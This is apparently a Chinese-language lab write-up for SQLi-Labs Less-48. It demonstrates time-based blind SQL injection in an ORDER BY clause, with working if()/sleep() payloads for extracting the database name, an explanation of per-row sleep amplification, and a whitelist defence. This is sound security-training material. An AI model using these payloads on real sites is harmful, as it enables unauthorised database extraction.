# SQLi-Labs Less-48 ORDER BY 时间盲注 通关笔记

> L46 有报错，L48 把报错也去掉了。
>
> **`ORDER BY` 后面只能用"行为"来观察——时间。**

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-48 (ORDER BY - Blind Based) |
| 地址 | `http://localhost/sqli-labs/Less-48/?sort=1` |
| 参数 | GET `sort` |
| 类型 | 数字型 + ORDER BY |
| 回显位 | ❌ |
| 报错输出 | ❌ |
| 唯一信号 | **响应时间** |

---

## 二、后台代码

```php
$id = $_GET['sort'];
$sql = "SELECT * FROM users ORDER BY $id";
// 无 mysqli_error，无任何输出
```

---

## 三、我的解题步骤

### 步骤 1：确认能用 `and`

```
?sort=1 and sleep(2)
```

**实测：响应时间 26 秒。**

**（为什么不是 2 秒？下面解释）**

### 步骤 2：确认条件控制

```
?sort=1 and if(1=1,sleep(2),0)     →  26 秒
?sort=1 and if(1=2,sleep(2),0)     →  0.02 秒
```

**一慢一快，布尔信号成立。**

### 步骤 3：问库名长度

```
?sort=1 and if(length(database())=8,sleep(2),0)   →  26 秒（真）
?sort=1 and if(length(database())=9,sleep(2),0)   →  0.02 秒（假）
```

### 步骤 4：问每一位

```
?sort=1 and if(ascii(substr(database(),1,1))=115,sleep(2),0)
```

---

## 四、原理分析

### 4.1 为什么 sleep(2) 变成了 26 秒

**这是本关最有意思的地方。**

```sql
SELECT * FROM users ORDER BY 1 and sleep(2)
```

**`ORDER BY` 后面的表达式，会**对每一行求值一次**。**

**`users` 表有 13 行 → `sleep(2)` 被执行 13 次 → 26 秒。**

**这也解释了为什么 L48 的盲注"特别好判断"——真假差异是 26 秒 vs 0.02 秒，非常明显。**

### 4.2 这对实战的启示

| 现象 | 含义 |
| --- | --- |
| 时间 ≈ 行数 × sleep 值 | 表达式在每行求值 |
| 时间 ≈ sleep 值 | 表达式只求值一次 |

**可以用来"顺便"判断表的行数。**

### 4.3 为什么只能盲注

| 方法 | 为什么不行 |
| --- | --- |
| union | `ORDER BY ... UNION` 语法错误 |
| 报错注入 | 没有 `mysqli_error` 输出 |
| 布尔盲注 | 页面输出固定（整个表），没有"有/无"差异 |

**只剩时间。**

---

## 五、踩坑

### 坑 1：以为 sleep 会把页面卡 2 秒

**实际是 26 秒（行数 × 2）。**

**如果 sleep 设 5 秒，会卡 65 秒。**

**建议 sleep 用 0.5~1 秒。**

### 坑 2：想用 union

**ORDER BY 后面不能接 union。**

### 坑 3：用 `and 1=1` 判断

**页面输出不变，看不出差别。必须用 if+sleep。**

---

## 六、防御

```php
$allow = ['1', '2', '3'];
if (!in_array($sort, $allow, true)) {
    $sort = '1';
}
$sql = "SELECT * FROM users ORDER BY $sort";
```

**外加：查询超时 `max_execution_time`，把 `sleep` 掐断。**

---

## 七、总结

| 要点 | 内容 |
| --- | --- |
| 注入点 | `ORDER BY $sort` |
| 信号 | 响应时间 |
| payload | `?sort=1 and if(条件,sleep(2),0)` |
| 现象 | **sleep 被执行"行数"次** |

**一句话**：

> **ORDER BY 里没有回显、没有报错，只剩时间。**
> **而且时间会被"行数"放大——真假差异反而更明显。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
- [OWASP: Blind SQL Injection](https://owasp.org/www-community/attacks/Blind_SQL_Injection)
